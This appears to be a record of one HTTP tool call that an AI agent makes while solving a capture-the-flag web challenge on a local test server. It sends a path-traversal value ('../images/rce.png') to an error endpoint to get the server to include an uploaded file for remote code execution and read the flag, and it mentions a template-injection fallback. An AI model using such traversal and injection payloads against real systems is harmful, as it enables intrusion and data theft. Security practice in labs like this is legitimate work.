# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, if 200 with flag content = flag extracted; if 500 = lipsum chain blocked, try config.__class__ variant","directly_call_identifier":"include_rce_png_read_flag","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.apTTVA.HHBk81jbuuBiaS770WPsS9OXIhs","keyword":"flag","method":"GET","query-params":"error_type=../images/rce.png\u0026error_message=test","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32792/error"}}
```

